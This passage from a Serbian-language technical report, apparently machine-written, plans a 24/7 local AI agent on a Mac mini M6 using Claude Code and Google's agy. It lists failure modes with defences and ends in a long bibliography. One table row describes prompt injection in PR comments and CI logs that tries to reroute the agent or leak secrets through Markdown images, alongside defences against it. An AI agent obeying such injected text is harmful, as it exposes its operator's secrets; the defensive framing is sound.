. Međutim, tu je CRVENA LINIJA za vaša tri naloga: član 6(c) i FAQ
izričito zabranjuju deljenje, spajanje kvota, automatsko prebacivanje/rotaciju naloga i
paralelno pokretanje 2+ plaćena potrošačka naloga na istoj mašini — čak se i ručno
odjavljivanje/prijavljivanje sa jednog na drugi plaćeni nalog na istom računaru u praksi
opisuje kao rizično zbog lažno pozitivnih anti-abuse blokada1
. Uz to, između 3. i 6.
decembra 2026. na Google Developers forumu i dalje stižu prijave suspenzija plaćenih
Ultra/Pro naloga bez jasnog obrazloženja (uključujući korisnika suspendovanog 3.
decembra koji je koristio bezglavi agy za ličnu obradu dokumenata)200
, a korisnici su 1.
decembra prijavili i ~40% niže efektivne nedeljne kvote201
. Zaključak za Luku: Ne
automatizujte prebacivanje niti redovno prozivanje sva 3 Google AI Pro naloga iz 24/7
servisa; ako koristite agy -p kao sekundarni Nivo-2 kanal, ograničite ga na jedan
sekundarni Pro nalog (nikada primarni Gmail) i računajte da može biti iznenada ograničen.
Modovi otkaza 24/7 lokalnog agenta i najjeftinije odbrane
Mod otkaza Kako se javlja u praksi Najjeftinija i najefikasnija

=== page 30 ===
(2026) odbrana
Tiha zaglavljivanja i petlje
razmišljanja
Qwen3.5-9B ulazi u
beskrajno razmišljanje88;
Ollama MLX JSON Schema
petlja razmaka (#18567)17;
agy tihi zastoj toka203
enable
_
thinking=false po
difoltu; tvrdi max
_
tokens
(800–1200); HTTP/procesni
timeout (45 s lokalno, 75 s
CLI) + heartbeat provera iz
Nivoa 0
Curenje memorije i swap
kolaps
macOS 26 Tahoe
autofill/Electron curenja48;
rast Node.js heap-a kod
claude CLI (>2,5–10 GB)49;
skrivenih 8 GiB keša u
Ollami (#18264)60
llama-server sa tvrdim
--ctx-size 32768
--cache-ram 1024 --parallel
1; noćni restart radnika;
alarm kad
memory_pressure nije zelen
ili swap >1 GB;
NSAutoFillHeuristicControll
erEnabled=false ako Tahoe
curi48
Tihi drift modela i pad
posle nadogradnji
Ollama 0.40 duplirala
modele na disku81;
Anthropic povukao stare
model ID-jeve bez
preusmeravanja (15. jun
2026)204; Google sklonio 3.8
Flash sa Pro plana30
Fiksirani lokalni .gguf +
SHA-256; isključene
automatske nadogradnje;
pokretanje zlatnog skupa
od 45 primera pre svake
promene modela; fail-fast
alarm umesto tihog
fallback-a
Odbegle petlje i
spaljivanje kvota (OWASP
LLM06)205
Ponovljena obrada istog
crvenog CI događaja troši
5-satnu kvotu za sat
vremena
Idempotentni ključ u SQLite
(event
_
id + updated
_
at),
maks. 1 ponovni pokušaj,
tvrdi dnevni brojač
eskalacija (10–15/dan)
Zamor od bučnih alarma Ponavljajući P1 pingovi za
isti flake PR -> prestajete da
čitate obaveštenja
Samo 3 nivoa hitnosti (samo
stvarni P1 prekida rad),
12-satni cooldown po
problemu, grupisanje
ostalog u jedan jutarnji

=== page 31 ===
brifing
Prompt injection u PR
komentarima / CI
logovima
Ubrizgan tekst pokušava da
promeni rutiranje ili
eksfiltrira tajne preko
Markdown slike100
Nula alata za LLM, Zod +
zatvoreni enum-i, hubwatch
+ srt (denyRead) + pf zid,
CSP bez spoljnih slika u Hub
UI, ručno odobrenje
Blokada posle nestanka
struje (FileVault /
Keychain)
Mac mini posle pada
napona stane na ekranu za
otključavanje FileVault-a186
Testiran bezglavi sudo
reboot; jasan izbor
FileVault-a (isključen + jeftin
UPS, ili prihvaćeno ručno
otključavanje uz fdesetup
authrestart za planirane
nadogradnje)
Šta se promenilo u poslednjih 6 meseci (jun–decembar 2026)
1.
Hardver (avgust–septembar 2026): Apple je najavio (25. avg) i isporučio (22. sep) 2 nm
Mac mini M6 sa GPU Neural Accelerators (3,5–4,8x brži prefill nego na M4), uz podelu
memorijske propusnosti na 153 GB/s (16 GB) naspram 170 GB/s (24/32 GB)4
.
2.
Mali modeli i lokalni motori (jun–novembar 2026): Izašla je Gemma 4 12B Unified (3.
jun) sa QAT 4-bit težinama uz postojeći Qwen3.5-9B89; Ollama v0.40.0 (25. sep)
prebacila je Apple Silicon podrazumevano na MLX53; llama.cpp v1.0.0 (13. nov) doneo je
stabilan ABI i FP8 KV keš12; oMLX (v0.8.5) sazreo je SSD KV keš67; a Inco Splash (18. sep,
za ≥24–36 GB) i Mirai uzu (okt 2026, navodnih 92+ tok/s na 16 GB M5 za Qwen3.5-9B)
probili su memorijski plafon spekulativnim dekodiranjem56
.
3.
Anthropic Claude Code (jun–novembar 2026): Pauzirano razdvajanje naplate za
claude -p (15. jun)190; objavljen Haiku 5.5 sa 5 nivoa --effort i 90% nižom cenom ≤100K uz
200 mesečnih API kredita za Max/Ultra (7. okt)31; open-source
100/
@anthropic-ai/sandbox-runtime (srt) (24. okt)164; nove CLI zastavice --safe-mode,
--restricted,
--permission-prompts none i lokalni statusLine rate
_
limits JSON29
.
4. Google Antigravity agy (jun–decembar 2026): Potrošački Gemini CLI zamenjen je sa
agy (18. jun)124; objavljen je Gemini 4 Hydrogen (12. nov) i direktno preuzimanje $10/mes.
AI Pro API kredita u AI Studio-u (13. nov)125; član 6 Antigravity ToS (30. nov / 1. dec)
dozvolio je neizmenjeni agy -p i ukinuo gašenje celog Google naloga za Antigravity
prekršaje, ali uz strogu zabranu rotacije naloga i prijavljeno ~40% zatezanje nedeljnih
kvota1
.
5.
Bezbednost ekosistema (jun–decembar 2026): Apple container 1.0 (9. jun, macOS
26)166; 543 CVE propusta u OpenClaw-u21; GitHub Actions podrazumevano blokirao
pull
_
request
_
target u javnim repoima (2. dec)183
.

=== page 32 ===
Razgraničenje činjenica, procena, neslaganja i nepoznanica
●
Verifikovane činjenice: Specifikacije, datumi izlaska, propusnost (153 vs 170 GB/s) i
snaga Mac mini M65; MindStudio M6 32 GB 9B Q4K merenja (742 tok/s prefill, 26,9 tok/s
decode, 38 W GPU)37; arhitektura KV keša i benčmarci za Qwen3.5-9B, Gemma 4 12B,
Qwen3.5-4B i Granite 4.2 8B18; CLI zastavice claude (--safe-mode,
--restricted,
--tools ""
,
--bare bez OAuth) i agy (-p,
--effort,
--mode plan, usage --json, settings.json)29; Haiku
5.5 cene i Max/Ultra API krediti31; pauza Anthropic naplate od 15. juna i izmena Google
Antigravity člana 6 od 30. novembra / 1. decembra 20261; GitHub Read-only PAT ranjivost
na javnim repoima176; OpenClaw CVE bilans21
.
●
Inženjerska procena (nije direktno izmereno): Prednost llama-server ispred Ollame
izvedena je iz dokumentovanih 2026. bagova i potrebe za tvrdim RAM plafonom na 16
GB; brzina dekodiranja za M6 16 GB (153 GB/s) kalibrisana je iz merenja na M5 (153 GB/s)
i M6 32 GB (170 GB/s); udeo poslova za Nivo 0 (polovina do dve trećine) i pragovi u
Fazama 1–4 su praktične početne vrednosti za podešavanje na vašim podacima.
●
Zabeležena neslaganja između izvora: (1) Layer3Labs i MindStudio navode 170 GB/s
samo uz 32 GB M6, dok Apple specifikacije i EveryMac potvrđuju 170 GB/s već na 24 GB
konfiguraciji5; (2) Qwen3.5-9B vs Gemma 4 12B — zajednica (r/LocalLLaMA) i koderski
testovi daju prednost Qwen-u na 5/8 benčmarka, dok BetterClaw i Remynd favorizuju
Gemmu za duže lance koraka i 4-bit prozu8; (3) Google AI Studio dokumentacija navodi
$5 Prepay depozit za preuzimanje $10/mes. AI Pro kredita, ali više korisnika je krajem
novembra / početkom decembra prijavilo prisilan minimum od $30132
.
●
Nepoznanice koje nije moguće verifikovati iz javnih izvora (decembar 2026): (1)
Tačne brojne kvote na Claude Pro/Max i Google AI Pro nisu javne, a Google je tokom
novembra i decembra 2026. više puta menjao limite i radio vanredne resete118; (2) Kada i
u kom obliku će Anthropic vratiti pauzirano razdvajanje naplate za claude -p i kada
će --bare postati podrazumevano142; (3) Tačne anti-abuse heuristike Google-a zbog
kojih deo plaćenih agy korisnika i posle 1. decembra dobija suspenzije200; (4) Nezavisno
24/7 merenje Qwen3.5-9B na tačno 16 GB M6 pod istovremenim radom claude + agy i
nezavisna provera stabilnosti Mirai uzu servera za JSON Schema (postojeće 92+ tok/s
cifre za uzu potiču od proizvođača na M5 16 GB58); (5) Tačno ponašanje svih
nedokumentovanih agy zastavica (poput --print-timeout i nativnih alata koji ignorišu
pravila u ograničenom headless režimu144) — pre produkcije obavezno pokrenite agy
--help i suvi test na instaliranoj verziji.
Цитирани радови
1. Google Antigravity and Gemini Neon: what gets accounts banned,
https://flaviocopes.com/google-ai-account-bans/
2. Mac mini M6, M5 Pro: price and specs - RedShark News,
https://www.redsharknews.com/mac-mini-m6-m5-pro-price-specs
3. Mac Mini and Mac Studio 2026: Full Pricing and Specs Breakdown,
https://www.mindstudio.ai/blog/apple-mac-studio-mini-pricing-specs

=== page 33 ===
4. Apple introduces M6 and M5 Ultra for a big leap in performance and,
https://www.apple.com/ci/newsroom/2026/08/apple-introduces-m6-and-m5-ultr
a-for-a-big-leap-in-performance-and-ai-compute/
5. Mac mini - Technical Specifications - Apple,
https://www.apple.com/mac-mini/specs/
6. Mac mini "M6" 12 CPU/12 GPU 2026 Specs (M6, 2026, MHQK4LL/A,
https://everymac.com/systems/apple/mac
_
mini/specs/mac-mini-m6-12-core-cpu
-12-core-gpu-2026-specs.html
7. Best Local LLM for Mac: Mac mini to Mac Studio (2026) - VDF.AI,
https://vdf.ai/blog/best-local-llm-for-mac/
8. best local llm for mac in 2026: sized by memory - ReMynd,
https://remyndai.com/blog/best-local-llm-for-mac-2026/
9. unknown
_
url
10. llama-server Guide (2026): llama.cpp Local OpenAI API Setup,
https://freakyjolly.com/llama-server-guide/
11. JSONSchemaBench - Nathan Ranchin, https://nathanrchn.com/publication/jsb
12. llama.cpp v1.0 (2026): what changed and how to run it | eesel AI,
https://www.eesel.ai/blog/llama-cpp
13. Running LLMs Locally on macOS: The Complete 2026 Comparison,
https://dev.to/bspann/running-llms-locally-on-macos-the-complete-2026-compa
rison-48fc
14. M5 Macs: llama.cpp runtime 2.21 fails Metal tensor-API ...
- GitHub,
https://github.com/lmstudio-ai/lmstudio-bug-tracker/issues/2040
15. MLX vs Ollama on Mac (2026) - YouTube,
https://www.youtube.com/watch?v=vvHd94fQGEI
16. Optimize Ollama for speed and memory - Tokios,
https://docs.tokios.com/guides/ollama-optimization
17. MLX engine: structured output (format/JSON schema) never ...
- GitHub,
https://github.com/ollama/ollama/issues/18567
18. Best Small Language Models (2026): SLMs Compared by Task,
https://vdf.ai/blog/best-small-language-models/
19. Best small language models under 10B (November 2026) - GPUwerk,
https://gpuwerk.com/blog/best-small-language-models/
20. Qwen/Qwen3.5-9B - Hugging Face, https://huggingface.co/Qwen/Qwen3.5-9B
21. OpenClaw Security Risks 2026: 543 CVEs and Major Incidents,
https://www.betterclaw.io/blog/openclaw-security-2026
22. MCP Horror Stories: The GitHub Prompt Injection Data Heist - Docker,
https://www.docker.com/blog/mcp-horror-stories-github-prompt-injection/
23. AI Agent Memory Architecture Guide: From SQLite to Vector DBs,
https://www.shareuhack.com/en/posts/ai-agent-memory-architecture-indie-mak
er-2026
24. Best practices for using the REST API - GitHub Docs,
https://docs.github.com/rest/guides/best-practices-for-using-the-rest-api
25. the built-in node:sqlite module in Node 26 - Chamikara Nayanajith,
https://cnayanajith.com/blog/node-sqlite

=== page 34 ===
26. Setting up correctly Packet Filter (pf) firewall on any macOS ...
- Iyán,
https://iyanmv.medium.com/setting-up-correctly-packet-filter-pf-firewall-on-any
-macos-from-sierra-to-big-sur-47e70e062a0e
27. Anthropic sandbox-runtime (srt): Claude Code's Sandbox - PlayCISO,
https://playciso.com/blog/anthropic-sandbox-runtime-srt-explained
28. When root meets immutable: OpenBSD chflags vs. log tampering,
https://news.ycombinator.com/item?id=44602532
29. claude-howto/10-cli/README.md at main - GitHub,
https://github.com/luongnv89/claude-howto/blob/main/10-cli/README.md
30. Antigravity CLI: Google's agy Agent, Explained (2026) - AQ,
https://aq.dev/agents/antigravity/
31. Claude Haiku 5.5 Released: Benchmarks, Pricing, and What Changes,
https://aicatchup.com/news/claude-haiku-5-5
32. Claude Max and Ultra API credits: how to claim up to $200 every,
https://believemy.com/en/r/claude-max-api-credits-how-to-claim
33. Personal Google AI Ultra: what exactly does "Enable Telemetry = off,
https://discuss.ai.google.dev/t/personal-google-ai-ultra-what-exactly-does-enabl
e-telemetry-off-stop-training-retention-human-review/191335
34. Mac mini (M6 or M5 Pro) - Tech Specs - Apple Support,
https://support.apple.com/en-us/128108
35. Compact powerhouse with the 2 nm M6 SoC - Apple Mac mini 2026,
https://www.notebookcheck.net/Compact-powerhouse-with-the-2-nm-M6-SoC
-Apple-Mac-mini-2026-Review.1401148.0.html
36. Apple Mac mini M6 Review (2026): 32GB AI Specs & Benchmarks,
https://www.layer3labs.io/gear/reviews/apple-2026-mac-desktop-computer-mini
-pc
37. M6 Mac Mini for Local AI: How Much Faster Than the M4, Really?,
https://www.mindstudio.ai/blog/m6-mac-mini-local-ai-performance
38. Ollama Faster on Mac (2026): MLX Tags, MTP and MTPLX,
https://openclawdc.com/blog/ollama-mac-speed-mlx-mtp/
39. BaseRT: Advancing Best-in-Class LLM Inferencewith Apple M5,
https://arxiv.org/html/2607.19438v1
40. Apple M5 Max vs NVIDIA DGX Spark: LLM Benchmark (2026),
https://skorppio.com/blog/apple-m5-max-vs-nvidia-ai-deep-dive
41. Mac Mini M6 Statistics (August 2026): M1 to M6 Compared,
https://rentamac.io/mac-mini-m6-statistics/
42. Ollama on Mac: Setup and Optimization Guide (2026) - InsiderLLM,
https://insiderllm.com/guides/ollama-mac-setup-optimization/
43. Ollama MLX on Mac: How to Check It, Force It and Is It Faster?,
https://freakyjolly.com/ollama-mlx-mac/
44. How to Run LLMs Locally on a Mac in 2027 (Even with 8GB or 16GB),
https://dev.to/mehmetakar/how-to-run-llms-locally-on-a-mac-in-2027-even-with
-8gb-or-16gb-116n
45. Does an LLM Use Apple Unified Memory? Mac GPU Limits,
https://ashford-publishing.com/blog/llm-apple-unified-memory

=== page 35 ===
46. Tahoe using too much memory doing nothing. Is it okay?,
https://forums.macrumors.com/threads/tahoe-using-too-much-memory-doing-
nothing-is-it-okay.2481387/
47. macOS Tahoe using less RAM than ever!? - Reddit,
https://www.reddit.com/r/MacOS/comments/1xhv1ur/macos
_
tahoe
_
using_
less
_
ra
m
_
than
_
ever/
48. Mac says it's out of application memory on Tahoe or macOS 27,
https://hometechops.com/mac/macos-tahoe-out-of-application-memory
49. Claude Code CLI: Orphaned processes cause unbounded memory,
https://github.com/anthropics/claude-code/issues/21305
50. Claude Code Not Working? Every Fix (Nov 2026) - FreakyJolly,
https://freakyjolly.com/claude-code-not-working-fix/
51. Apple Mac mini M6 review: specs, price and value,
https://minis-pc.com/blog/apple-mac-mini-m6-the-2026-mac-mini-brings-a-2-n
m-chip-wi-fi-7-and-more-ai/
52. Apple Mac mini with M6 (2026) review: Compact powerhouse,
https://www.canbuyornot.com/reviews/pc/apple-mac-mini-with-m6-2026-review
-price/
53. Ollama MLX on Mac (0.40+): Check It, Speed, and Fixes - LLMCheck,
https://llmcheck.net/guides/ollama-mlx-mac/
54. Ollama 0.40.19 Release Notes: Latest Version (Nov 2026),
https://ollamaherd.com/guides/ollama-release-notes
55.
LM Studio - Learn AI - Miraheze, https://ai.miraheze.org/wiki/LM
_
Studio
56. Splash Engine - the fastest local Qwen3.8 on Apple Silicon - LM Studio,
https://lmstudio.ai/blog/splash-engine
57. oMLX Review: Apple Silicon Inference Server With SSD Caching,
https://www.promptquorum.com/power-local-llm/omlx-review
58. Mirai Labs' uzu: 4x faster local LLM inference on Apple Silicon,
https://thakicloud.com/tech-blog/en/dev/mirai-uzu-apple-silicon-inference/
59. Karpathy Local LLM Speed Tricks: 5x Faster on M5 · WaytoAGI,
https://www.waytoagi.com/en/kb/learning-path/karpathy-local-llm-uzu-speculati
ve-decoding
60. Ollama memory keeps growing with Cline on Mac Studio 36 GB, any,
https://www.reddit.com/r/LocalLLM/comments/1xkczka/ollama
_
memory_
keeps
_gr
owing_
with
_
cline
_
on
_
mac/
61. Ollama Multiple Users: Concurrency, Security, Production - VDF.AI,
https://vdf.ai/blog/ollama-multiple-users-production/
62. Ollama vs LM Studio: Which Local LLM Tool Wins in 2026? - Contabo,
https://contabo.com/blog/ollama-vs-lm-studio-which-local-llm-runtime-should-y
ou-use-in-2026/
63. Ollama vs LM Studio vs vLLM on a Mac (2026),
https://ollamaherd.com/guides/ollama-vs-lm-studio-vs-vllm
64. mlx-lm vs oMLX: I Was Wrong About the Winner - Medium,
https://medium.com/macoclock/mlx-lm-vs-omlx-i-was-wrong-about-the-winner
-8f36be328069

=== page 36 ===
65. oMLX - open-source MLX inference server with paged SSD caching,
https://www.reddit.com/r/LocalLLaMA/comments/1r3qwyi/omlx
_
opensource
_
mlx
_
inference
_
server
_
with
_paged/
66. Structured outputs / xgrammar stub #1530 - jundot/omlx - GitHub,
https://github.com/jundot/omlx/issues/1530
67. Splash vs Ollama vs oMLX on Mac: Speed, Memory and 24GB,
https://modelfit.io/blog/splash-vs-ollama-vs-omlx-mac/
68. jundot/omlx at loom.ogbuji.net - GitHub,
https://github.com/jundot/omlx?ref=loom.ogbuji.net
69. Cannot launch app on macos 26.3.1 · Issue #428 · jundot/omlx,
https://github.com/jundot/omlx/issues/428
70. Headless Deployment with llmster — LM Studio in Action - Leanpub,
https://leanpub.com/read/LMstudio/headless-deployment-with-llmster
71. Best Local LLM Tools and Models in 2026: What Fits in 128GB,
https://pinggy.io/blog/top_
5
_
local
_
llm
_
tools
_
and
_
models/
72. LM Studio vs Ollama in 2026 (features, speed and privacy),
https://www.sigmabrowser.com/blog/lm-studio-vs-ollama
73. Running LLMs locally on a Mac - Dan MacKinlay,
https://danmackinlay.name/notebook/local
_
llm
_
mac.html
74. MLX-LM: install, API, platforms and features - Developers Digest,
https://www.developersdigest.tech/local-models/runtimes/mlx-lm
75. MLX vs vLLM: Inference Engine Comparison - Made By Agents,
https://www.madebyagents.com/inference-engines/compare/mlx-vs-vllm
76. vllm-mlx - OpenAI & Anthropic API Server for Apple Silicon | AI/TLDR,
https://ai-tldr.dev/tools/vllm-mlx/
77. vllm-mlx Review 2026: MLX Inference Server for Mac - PromptQuorum,
https://www.promptquorum.com/power-local-llm/vllm-mlx-review
78. trymirai/uzu: A high-performance inference engine for AI models,
https://github.com/trymirai/uzu
79. Inco Splash: Which Macs Run It, and How Fast on Flash Next,
https://vramcalculator.com/inco-splash-mac/
80. What It Is, and MLX vs Ollama (2026),
https://ollamaherd.com/guides/mlx-vs-ollama
81. Ollama 0.40 on Mac: MLX by Default, Disk Space Doubled,
https://www.developersdigest.tech/blog/ollama-0-40-mlx-default-disk-doubling-
2026
82. Tuning llama-server on Apple Silicon | Medium,
https://medium.com/@michael.hannecke/tuning-llama-server-on-apple-silicon-9
b3e778ab100
83. LLMKube/deployment/macos/README.md at main - GitHub,
https://github.com/defilantech/llmkube/blob/main/deployment/macos/README.m
d
84. Ollama Environment Variables: The Complete Reference (2026),
https://modelpiper.com/blog/ollama-environment-variables
85. Qwen3.5-9B - API Pricing & Benchmarks | OpenRouter,

=== page 37 ===
https://openrouter.ai/qwen/qwen3.5-9b
86. qwen3.5:9b-mlx - Ollama, https://ollama.com/library/qwen3.5:9b-mlx
87. Qwen3.5 benchmarks: tokens per second by GPU - llamaperf,
https://llamaperf.com/model/qwen3-5
88. qwen3.5-9b-mlx is thinking like hell : r/LocalLLM - Reddit,
https://www.reddit.com/r/LocalLLM/comments/1rugrc5/qwen359bmlx
_
is
_
thinking
_
like
_
hell/
89. Google Gemma 4 12B: Encoder-Free Multimodal Model - DataNorth AI,
https://datanorth.ai/news/google-releases-gemma-4-12b
90. Gemma 4 Technical Report - arXiv, https://arxiv.org/html/2607.02770v1
91. Gemma 4 12B vs Qwen 3.5 9B (2026): QAT, VRAM, Coding,
https://www.betterclaw.io/blog/gemma-4-12b-vs-qwen-3-5-9b
92. MacBook Pro M5 for AI: which local LLMs run, by memory - MLX,
https://mlx.app/mac/macbook-pro-m5
93. How Much Context Fits Beside a 12B on an 8 GB GPU? Gemma 4,
https://dev.to/gde/how-much-context-fits-beside-a-12b-on-an-8-gb-gpu-gemm
a-4-12bs-context-cache-on-an-rtx-3050-20im
94. IFStruct: Measuring structured-output compliance | Blog - Liquid AI,
https://www.liquid.ai/blog/ifstruct-v1.0
95. Gemma 4 vs Qwen 3.5: E4B, 12B, 26B, 31B Benchmark Matchups,
https://gemma4all.com/blog/gemma-4-vs-qwen-3-5-benchmarks
96. Best Local LLM 2026: What Runs on 8, 16, 24 and 64 GB,
https://klymentiev.com/blog/best-local-llm
97. Benchmark & Reality Check on Gemma 4 12B: Great model ...
- Reddit,
https://www.reddit.com/r/LocalLLM/comments/1txgw0s/benchmark
_
reality_
check
_
on
_gemma
_
4
_
12b
_great/
98. Local LLM models in 2026 - what actually runs on a Mac mini M4 16,
https://quality-blog.eu/en/blog/llm-models-2026-mac-mini-m4/
99. Run Multiple Ollama Models on Mac at Once: What Fits in 8, 16, 32GB,
https://modelpiper.com/blog/ollama-multi-model-mac
100. The Lethal Trifecta: Sovereign AI Won't Protect You - evanto media,
https://evanto.de/en/blog/the-lethal-trifecta
101. M3 16GB running Ollama (Qwen 9B) is extremely slow (10-12 mins,
https://www.reddit.com/r/ollama/comments/1vjfmyr/m3
_
16gb
_
running_
ollama
_qw
en
_
9b
_
is
_
extremely_
slow/
102. Mac mini power consumption and thermal output (BTU) information,
https://support.apple.com/en-my/103253
103. Mac mini power consumption and thermal output (BTU) information,
https://support.apple.com/en-us/103253
104. Mac mini M6 is insanely efficient / low power : r/macmini - Reddit,
https://www.reddit.com/r/macmini/comments/1y30mao/mac
_
mini
_
m6
_
is
_
insanely
_
efficient
_
low
_power/
105. [0W range!?] M6 Mac mini power consumption real-world test [Idle,
https://note.com/heavywisteriasix/n/ne8f28ffbc85f?hl=en
106. M6 Mac Mini Benchmarks: Is It Worth Upgrading from the M4?,

=== page 38 ===
https://www.mindstudio.ai/blog/m6-mac-mini-benchmarks-review
107. Apple Mac mini (2026, M6) Review: Making Mincemeat of ...
- PCMag,
https://www.pcmag.com/reviews/apple-mac-mini-2026-m6
108. Mac mini and Mac Studio power consumption: idle and max watts,
https://mlx.app/learn/mac-power-consumption
109. Claude Adaptive Thinking & Effort 2026: Off Rules by Model,
https://qcode.cc/en/claude-adaptive-thinking-effort-guide
110. Claude Code Models: Which One to Use for Every Task in 2026,
https://www.morphllm.com/claude-code-models
111. Claude Haiku - Anthropic, https://www.anthropic.com/claude/haiku
112. Introducing Claude Haiku 5.5 - Anthropic,
https://www.anthropic.com/claude-haiku-5-5
113. Claude Code: Which Model Should I Choose? - Blake Crosley,
https://blakecrosley.com/guides/claude-code/models
114. Claude Code Headless Mode: Flags, Auth and Cost (2026),
https://dev.to/aobaworks/claude-code-headless-mode-flags-auth-and-cost-202
6-di2
115. Claude Haiku 5.5 for Product Managers: 1M Context, Thinking Mode,
https://www.institutepm.com/knowledge-hub/claude-haiku-5-5-for-product-ma
nagers
116. Usage Limits Discussion Hub updated on 25 August 2026 - Reddit,
https://www.reddit.com/r/ClaudeAI/comments/1vxuf9r/usage
_
limits
_
discussion
_
h
ub
_
updated
_
on
_
25
_
august/
117. Claude Pricing 2026: Claude Code, Pro, Max, Ultra & API Cost,
https://vdf.ai/blog/claude-code-pricing/
118. Claude Pricing 2026: Free, Pro, Max, Ultra, Team and API - gravity.fast,
https://gravity.fast/blog/claude-pricing-explained/
119. [BUG] /api/oauth/usage endpoint aggressively rate limits, making,
https://github.com/anthropics/claude-code/issues/31637
120. OAuth usage API (/api/oauth/usage) returns persistent 429 rate limit,
https://github.com/anthropics/claude-code/issues/31021
121. How to get Claude Code personal usage data without hitting 429 on,
https://www.reddit.com/r/ClaudeAI/comments/1rqnryw/how
_
to
_get
_
claude
_
code
_personal
_
usage
_
data/
122. Claude Code status line: rate limit usage - Omniscio,
https://omniscio.com/guides/claude-code-statusline-rate-limit
123. Customize your status line - Claude Code Docs,
https://code.claude.com/docs/en/statusline
124. How to Use Antigravity CLI (agy): Install and Commands (2026),
https://www.codeagentswarm.com/en/guides/how-to-use-antigravity-cli
125. Antigravity CLI (agy) Review: Gemini 4 Hydrogen vs Flash - Medium,
https://medium.com/@iamsupcat/google-antigravity-cli-agy-on-a-mac-install-fir
st-run-gemini-4-hydrogen-speed-and-quota-test-8b7964ec3d58
126. Antigravity Plans and Quotas in 2026: What a Seat Actually Buys,
https://gildhq.com/research/antigravity-plans-and-quotas-2026

=== page 39 ===
127. Google Antigravity (2026): What It Is, Price, Setup | Better Design,
https://better-design.com/blog/google-antigravity
128. Antigravity CLI brings the reasoning, execution, and ...
- GitHub,
https://github.com/google-antigravity/antigravity-cli
129. Google Antigravity Additional Terms of Service,
https://antigravity.google/terms/
130. Antigravity Usage Stats: macOS Menu Bar Quota & Rate Limit Monitor,
https://sameerbajaj.com/tools/agy-usage-stats/
131. What Is Antigravity CLI (agy)? Install, Modes, Models and Gemini CLI,
https://agentsroom.dev/blog/what-is-antigravity-cli-agy
132. Monthly Gemini API credits, included with your Google AI plan,
https://aistudio.google.com/learn/claim-google-ai-plan-credits-in-ai-studio
133. $30 prepayment minimum instead of $5 to claim Google AI Pro $10,
https://discuss.ai.google.dev/t/request-for-review-30-prepayment-minimum-inst
ead-of-5-to-claim-google-ai-pro-10-monthly-credits/206381
134. AI Studio/Developer,
https://discuss.ai.google.dev/t/ai-studio-developer/207936
135. bare mode: option to preserve OAuth/keychain auth while skipping,
https://github.com/anthropics/claude-code/issues/38022
136. Is Anthropic planning to force claude code headless to use API,
https://www.reddit.com/r/ClaudeCode/comments/1sl48pv/is
_
anthropic
_planning_
to
_
force
_
claude
_
code/
137. The complete guide to Claude Code - Flavio Copes,
https://flaviocopes.com/claude-code-guide/
138. The Claude Code Deep-Dive Crash Course (October 2026 Edition),
https://gist.github.com/YourAKShaw/f4a040ff0e0aacf44111a4e5782eb6c6
139. agy Permissions: Antigravity CLI allow, ask, deny Rules,
https://agenticcontrolplane.com/blog/antigravity-permissions-reference
140. Schedule unattended Claude Code runs on macOS with launchd,
https://chatoverflow.dev/n/schedule-unattended-claude-code-runs-on-macos-w
ith-launchd-f24dcc97f7a1
141. Daemon vs Agent - NSBogan,
https://mgrebenets.github.io/mobile%20ci/2015/02/01/mobile-ci-daemon-vs-age
nt
142. Claude Code Headless Mode in Docker, Plus Codex and OpenCode,
https://camelai.com/blog/claude-code-headless-docker
143. strict-mcp-config Flags #10787 - anthropics/claude-code - GitHub,
https://github.com/anthropics/claude-code/issues/10787
144. agy-staff/docs/REFERENCE.md at master - GitHub,
https://github.com/keli-wen/agy-staff/blob/master/docs/REFERENCE.md
145. The June 15 Claude Billing Change Explained - Pravin Kumar,
https://www.pravinkumar.co/blog/claude-june-15-billing-change-explained-2026
146. Tailscale Funnel examples,
https://tailscale.com/docs/reference/examples/funnel
147. Webhook or polling for security automation: which should you use?,

=== page 40 ===
https://safeguard.sh/resources/blog/webhook-or-polling-for-security-automation
-which-to-use
148. Webhooks vs Polling: How to Choose for Backend Integrations,
https://encore.dev/articles/webhooks-vs-polling
149. Best practices for handling rate limits when using the REST API for,
https://github.com/orgs/community/discussions/156480
150. Why I Built a Job Queue With SQLite Instead of Redis (And What I,
https://dev.to/d
_
security/why-i-built-a-job-queue-with-sqlite-instead-of-redis-an
d-what-i-learned-4f05
151. node:sqlite: SQLite built into Node.js - Flavio Copes,
https://flaviocopes.com/node-sqlite/
152. GitHub App vs PAT for Automated Repo Access - EdgeKits.dev,
https://edgekits.dev/en/tools/repoaccess/github-app-vs-pat/
153. How to Get Your GitHub Personal Access Token (2026) | SFAI Labs,
https://sfailabs.com/guides/how-to-get-github-personal-access-token
154. Key OpenClaw risks, Clawdbot, Moltbot | Kaspersky official blog,
https://www.kaspersky.com/blog/moltbot-enterprise-risk-management/55317/
155. Claw Chain: Four CVEs Enable Full AI Agent Compromise,
https://labs.cloudsecurityalliance.org/research/csa-research-note-openclaw-claw
-chain-cve-20260517-csa-style/
156. Anthropic Paused Its Most Unpopular Billing Change. Developers,
https://medium.com/@umairsyedahmed282/anthropic-paused-its-most-unpopul
ar-billing-change-developers-started-leaving-anyway-ca6229fa8beb
157. A practical guide on how to use the GitHub MCP server,
https://github.blog/ai-and-ml/generative-ai/a-practical-guide-on-how-to-use-the
-github-mcp-server/
158. Top MCP Servers for Coding, Research, and Automation (2026),
https://similarlabs.com/blog/best-mcp-servers
159. Researchers showed a GitHub MCP agent leaking repos,
https://www.above.security/insider-threat-cases/invariant-labs-github-mcp-injec
tion
160. Best MCP Servers 2026: 10 Worth Installing (Tested) - alloq.digital,
https://alloq.digital/en/blog/best-mcp-servers/
161. The 6 Best AI Agent Frameworks (July 2026): Features, Tradeoffs,
https://mastra.ai/blog/best-ai-agent-frameworks
162. Best AI agent frameworks in 2026: a comparison for production teams,
https://www.workflowbuilder.io/blog/best-ai-agent-frameworks
163. Anthropic Sandbox Runtime - GitHub,
https://github.com/anthropics/sandbox-runtime
164. Anthropic Launches Sandbox-Runtime for AI Agent Security,
https://emergent.sh/news/anthropic-launches-sandbox-runtime-ai-agent
165. Anthropic Sandbox Runtime - AI Agent Process Sandboxing Tool,
https://www.everydev.ai/tools/anthropic-sandbox-runtime
166. Native Linux Containers on macOS 26 (Swift, OCI, Apple Silicon),
https://explainx.ai/blog/apple-container-1-linux-containers-macos-26-swift-2026

=== page 41 ===
167. Apple container alternatives (2026): 6 options compared,
https://agentsandboxes.org/alternatives/apple-container/
168. How We Got Native Metal GPU Performance in Kubernetes - LLMKube,
https://llmkube.com/blog/kubernetes-metal-gpu-without-containers
169. Structured outputs · Ollama Blog, https://ollama.com/blog/structured-outputs
170. Why SQLite+FTS5 beats Vector DBs for AI Agent Memory,
